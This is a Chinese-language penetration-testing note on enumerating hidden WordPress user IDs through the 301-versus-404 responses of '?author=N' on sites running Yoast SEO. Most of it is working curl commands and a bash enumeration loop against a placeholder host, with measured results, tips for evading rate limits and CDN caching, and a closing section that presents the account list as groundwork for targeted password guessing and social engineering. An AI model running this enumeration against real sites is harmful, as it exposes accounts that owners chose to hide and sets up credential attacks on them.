# WordPress 子目录站 + Yoast 关闭作者归档：?author=N 的 301 vs 404 存在性 oracle

实测目标形态：WordPress 装在子路径 `/blog`，前置 CDN，装 Yoast SEO。
Yoast/主题把作者归档重定向掉之后，`?author=N` 不再返回 301 → `/author/<slug>/`，
而是 301 到博客目录本身（`Location: https://<HOST>/blog`）。
于是判据退化为**状态码二分**：301 = 该 ID 存在，404 = 不存在。

## 0. 适用面与前置

- 目标为 WordPress，REST 通常开放；站点可挂在子目录（本例 `/blog`）。
- 无账号、无 Cookie、无 nonce。
- 执行机有系统代理时必须 `curl --noproxy '*'`，否则容易拿到代理/中间层改写的结果。
- 建议请求间隔 ≥5–10s：实测约 9–11 次快速请求后出现 429（限速存在，但 oracle 在窗口外稳定）。

## 1. 基线：REST 会隐藏账号

```bash
T=https://<HOST>
P=/blog          # 根目录安装则 P=""
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

curl -sS --noproxy '*' -A "$UA" \
  "$T$P/wp-json/wp/v2/users?per_page=100" | jq -r '.[] | "\(.id)\t\(.slug)"'
```

实测只返回 2 个账号（id=1、id=2），而站点实际有 9 个。**不能拿这个列表当账号全集**，
下面的 author oracle 就是用来补差集的。

## 2. 两点校准（先证明 oracle 成立，再枚举）

```bash
# 已存在的 ID（一般 1 号一定有内容/管理员）
curl -sS -o /dev/null -D - --noproxy '*' -A "$UA" "$T$P/?author=1" \
  | grep -Ei '^(HTTP/|location:|x-redirect-by:|content-length:)'

# 大概率不存在的 ID
curl -sS -o /dev/null -D - --noproxy '*' -A "$UA" "$T$P/?author=6" \
  | grep -Ei '^(HTTP/|location:|content-length:)'
```

实测：

```
author=1 -> HTTP/2 301   Location: https://<HOST>/blog   X-Redirect-By: Yoast SEO
author=6 -> HTTP/2 404   主题 404 页，Content-Length ≈ 65283
```

关键点：301 的 `Location` 是**博客目录**，不是 `/author/<slug>/`；
`X-Redirect-By: Yoast SEO` 是这类形态的强指纹。

## 3. 批量枚举（带三要素判定 + 限速）

```bash
for i in $(seq 1 50); do
  printf 'author=%-4s ' "$i"
  curl -sS -o /dev/null --noproxy '*' -A "$UA" \
    -w '%{http_code} %{size_download} %{redirect_url}\n' \
    "$T$P/?author=$i&cb=$RANDOM"
  sleep 6
done
```

判据：

| 响应 | 结论 |
|---|---|
| 301 + redirect_url 指向 `$P` / `$P/`（如 `https://<HOST>/blog`） | 该 user ID 存在 |
| 404 + 主题 404 页（体积基本恒定，实测 ≈65283） | 该 ID 不存在 |
| 200 + 正常作者归档页（渲染出文章列表/`data-author`） | 该 ID 存在（未装 Yoast 或未关归档） |
| 429 | 触发限速，停 30–60s，降频到 ≥10s 后继续 |

实测结果：1/2/3/4/5/7/8/9/10 → 301；6、11–14、16–20、50/100/500/1000/9999 → 404。
与 REST 列表取差集，得到 7 个「REST 不可见但真实存在」的账号 ID。

## 4. 交叉验证（已知 slug 时）

```bash
# 直接路径形态
curl -sS -o /dev/null -w '%{http_code}\n' --noproxy '*' -A "$UA" "$T$P/author/<slug>/"
# 查询参数形态
curl -sS -o /dev/null -w '%{http_code}\n' --noproxy '*' -A "$UA" "$T$P/?author_name=<slug>"
```

实测：`/blog/author/manager9545/` → 301、`/blog/author/zzznotexist123/` → 404；
`?author_name=manager9545` → 301、随机 slug → 404。与 ID 通道结论一致。

## 5. 判据汇总

| 现象 | 结论 |
|---|---|
| `?author=1` → 301 到博客目录 + `X-Redirect-By: Yoast SEO` | 作者归档被 Yoast 关闭，但 ID 存在性 oracle 成立 |
| `?author=N` → 404 且体积恒定 | ID 不存在 |
| REST users 列表只有少数账号 | REST 过滤了不可公开作者，需 author 补差集 |
| 已知 slug 路径 301 / 随机 slug 404 | slug 通道与 ID 通道一致，可互相印证 |

## 6. 失败与误判（按概率排序）

1. **没加 `--noproxy '*'`**：经平台代理出现 TLS 挂起、回包改写，看到假 404/假 301。先直连复测。
2. **两点校准没做就枚举**：站点可能对所有 `?author=N` 统一 200 首页或统一 404（安全插件/CDN 兜底），
   此时没有 oracle，别把「全 404」当成「没有用户」。
3. **固定链接为 plain 或主题未关归档**：`?author=N` 直接 200 渲染作者页 → 改比 body
   （`<body class="archive author ...">`、作者名、文章条数），不再靠状态码。
4. **CDN 缓存了 301/404**：给 URL 加随机 `cb=` 参数，或换出口 IP 复测。
5. **只看到 429**：限速生效。间隔 ≥10s、串行单发；不要在 429 时下结论。
6. **子目录前缀漏写**：`/blog` 漏掉会落到主站 SPA，返回完全不同的 200/404，判据失效；先确认 WP 根位置
   （常见 `/<sub>/wp-json/`、`/<sub>/wp-login.php` 可访问）。

## 7. 该 oracle 的价值与边界

- 价值：在 REST 用户列表被插件过滤（`rest_endpoints` 裁掉不可公开作者）时，仍能拿到
  **真实的账号 ID 清单与员工规模**，为后续定向口令验证/社工收敛提供分母；
  也能验证「REST 列表不全」这一事实，避免误报「站点只有一个管理员」。
- 边界：本条 301 不带 slug，**枚举到的是 ID 不是用户名**。要落到可用登录名，还需
  `?author_name=<候选>` 猜测、REST/`oembed` 作者链接、页面署名、或 wp-login/lostpassword 错误文案。
- 全程只读 GET，不触发任何写端点。